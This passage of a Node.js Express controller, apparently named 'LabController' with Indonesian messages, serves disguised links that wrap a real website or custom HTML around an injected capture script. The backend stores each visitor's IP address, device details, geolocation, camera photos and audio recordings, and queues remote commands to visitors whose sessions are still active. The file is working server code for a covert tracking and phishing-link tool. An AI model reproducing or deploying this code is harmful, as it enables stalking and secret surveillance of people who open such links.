      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async deleteMedia(req, res) {
    try {
      const owner = req.user && req.user.username;
      const { captureId, filename } = req.params;
      if (!isSafeMediaFile(filename)) {
        return res.status(400).json({ error: 'Nama file tidak valid' });
      }

      const captures = loadCaptures();
      const capture = captures.find((item) => item.id === captureId);
      if (!capture) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }
      const link = loadLinkById(capture.linkId);
      if (!link || link.owner !== owner) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }

      const media = capture.media || { photos: [], audios: [] };
      const photos = media.photos || [];
      const audios = media.audios || [];
      let removed = false;

      const photoIdx = photos.findIndex((item) => item.file === filename);
      if (photoIdx !== -1) {
        photos.splice(photoIdx, 1);
        removed = true;
      }
      const audioIdx = audios.findIndex((item) => item.file === filename);
      if (audioIdx !== -1) {
        audios.splice(audioIdx, 1);
        removed = true;
      }
      if (!removed) {
        return res.status(404).json({ error: 'Media tidak ditemukan' });
      }

      capture.media = { photos, audios };
      capture.updatedAt = Date.now();
      saveCaptures(captures);

      try {
        const fullPath = path.join(LAB_UPLOAD_DIR, filename);
        if (fs.existsSync(fullPath)) fs.unlinkSync(fullPath);
      } catch (err) {
        logger.warn('LAB', `Gagal menghapus file media ${filename}: ${err.message}`);
      }

      logger.info('LAB', `Media ${filename} dihapus oleh ${owner}`);
      return res.json({ success: true, removed: filename });
    } catch (err) {
      logger.error('LAB', `deleteMedia error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async sendCommand(req, res) {
    try {
      const owner = req.user && req.user.username;
      const { captureId } = req.params;
      const { action } = req.body || {};

      if (!COMMAND_ACTIONS.includes(action)) {
        return res.status(400).json({
          error: `Aksi tidak valid. Pilihan: ${COMMAND_ACTIONS.join(', ')}`,
        });
      }

      const capture = loadCaptures().find((item) => item.id === captureId);
      if (!capture) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }
      const link = loadLinkById(capture.linkId);
      if (!link || link.owner !== owner) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }
      if (!actionAllowed(link, action)) {
        return res.status(403).json({
          error: `Permission untuk aksi '${action}' tidak aktif pada link ini`,
        });
      }
      if (!presence.isSessionActive(link.id, capture.sessionId)) {
        return res.status(409).json({
          error: 'Sesi pengunjung sudah tidak aktif',
          active: false,
        });
      }

      presence.queueCommand(link.id, capture.sessionId, action);
      return res.json({ success: true, queued: 1, action });
    } catch (err) {
      logger.error('LAB', `sendCommand error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async renderPage(req, res) {
    try {
      const { id } = req.params;
      const link = loadLinkById(id);
      if (!link) {
        return res.status(404).type('html').send(buildNotFoundPage());
      }

      const script = buildCaptureScript(link, req);
      res.setHeader('Cache-Control', 'no-store');
      res.setHeader('Referrer-Policy', 'no-referrer');
      logger.info(
        'LAB',
        `Halaman /r/${id} dibuka oleh ${getClientIp(req) || 'unknown'}`,
      );

      if (link.appearance.mode === 'html') {
        const page = injectCaptureScript(
          link.appearance.customHtml || '',
          script,
        );
        return res.type('html').send(page);
      }

      const target = link.appearance.displayUrl;
      let finalUrl = target;
      let pageTitle = '';
      let fetchedHtml = null;
      let allowIframe = true;

      try {
        const response = await axios.get(target, {
          timeout: URL_FETCH_TIMEOUT_MS,
          maxContentLength: URL_FETCH_MAX_BYTES,
          maxRedirects: 3,
          responseType: 'text',
          validateStatus: (status) => status >= 200 && status < 400,
          headers: {
            'User-Agent':
              req.get('user-agent') ||
              'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/126 Mobile Safari/537.36',
          },
        });
        if (
          response.request &&
          response.request.res &&
          response.request.res.responseUrl
        ) {
          finalUrl = response.request.res.responseUrl;
        }
        allowIframe = isEmbeddableInIframe(response.headers);
        const contentType = String(response.headers['content-type'] || '');
        if (
          contentType.includes('text/html') &&
          typeof response.data === 'string' &&
          response.data.trim().length > 0
        ) {
          fetchedHtml = response.data;
          pageTitle = extractHtmlTitle(fetchedHtml);
        }
      } catch (err) {
        logger.warn('LAB', `Preview URL gagal (${target}): ${err.message}`);
      }

      if (allowIframe) {
        return res
          .type('html')
          .send(buildIframeFallback(finalUrl, script, pageTitle));
      }

      if (fetchedHtml) {
        return res
          .type('html')
          .send(injectCaptureScript(injectBaseHref(fetchedHtml, finalUrl), script));
      }

      return res
        .type('html')
        .send(buildIframeFallback(finalUrl, script, pageTitle));
    } catch (err) {
      logger.error('LAB', `renderPage error: ${err.message}`);
      return res.status(500).type('html').send(buildNotFoundPage());
    }
  }

  static async submitCapture(req, res) {
    try {
      const { id } = req.params;
      const link = loadLinkById(id);
      if (!link) {
        return res.status(404).json({ error: 'Link tidak ditemukan' });
      }

      const body = req.body || {};
      const sessionId =
        typeof body.sessionId === 'string' ? body.sessionId.slice(0, 120) : '';
      if (!sessionId) {
        return res.status(400).json({ error: 'sessionId wajib diisi' });
      }

      const now = Date.now();
      const captures = loadCaptures();
      let capture = captures.find(
        (item) => item.linkId === id && item.sessionId === sessionId,
      );
      const clientIp = getClientIp(req);
      if (!capture) {
        capture = {
          id: makeCaptureId(),
          linkId: id,
          sessionId,
          ip: clientIp,
          createdAt: now,
          updatedAt: now,
          device: null,
          location: null,
          media: { photos: [], audios: [] },
        };
        captures.push(capture);
      } else if (!capture.ip && clientIp) {
        capture.ip = clientIp;
      }
      capture.updatedAt = now;

      const warnings = [];

      if (link.permissions.deviceInfo) {
        const device = sanitizeDevice(body.device);
        if (device) capture.device = device;
      }
      if (link.permissions.location) {
        const location = sanitizeLocation(body.location);
        if (location) capture.location = location;
      }
      if (link.permissions.camera && body.photo) {
        const result = saveMedia(capture, 'photo', body.photo);
        if (result.error) warnings.push(`foto: ${result.error}`);
        else if (result.entry) capture.media.photos.push(result.entry);
      }
      if (link.permissions.audio && body.audio) {
        const result = saveMedia(capture, 'audio', body.audio);
        if (result.error) warnings.push(`audio: ${result.error}`);
        else if (result.entry) capture.media.audios.push(result.entry);
      }

      saveCaptures(captures);

      const receivedFields = [
        body.device ? 'device' : null,
        body.location ? 'location' : null,
        body.photo ? 'photo' : null,
        body.audio ? 'audio' : null,
      ]
        .filter(Boolean)
        .join(', ');
      logger.info(
        'LAB',
        `Capture ${capture.id} (link ${id}) dari ${clientIp || 'unknown'}: ` +
          `${receivedFields || 'kosong'}` +
          (warnings.length ? ` [warnings: ${warnings.join('; ')}]` : ''),
      );

      return res.json({
        success: true,
        captureId: capture.id,
        warnings,
      });
    } catch (err) {
      logger.error('LAB', `submitCapture error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async presencePing(req, res) {
    try {
      const { id, sessionId } = req.params;
      const link = loadLinkById(id);
      if (!link) {
        return res.status(404).json({ error: 'Link tidak ditemukan' });
      }
      const commands = presence
        .heartbeat(id, String(sessionId).slice(0, 120))
        .filter((action) => actionAllowed(link, action));
      return res.json({ ok: true, commands });
    } catch (err) {
      logger.error('LAB', `presencePing error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async presenceLeave(req, res) {
    try {
      const { id, sessionId } = req.params;
      presence.leave(id, String(sessionId).slice(0, 120));
      return res.json({ ok: true });
    } catch (err) {
      logger.error('LAB', `presenceLeave error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }
}

module.exports = LabController;
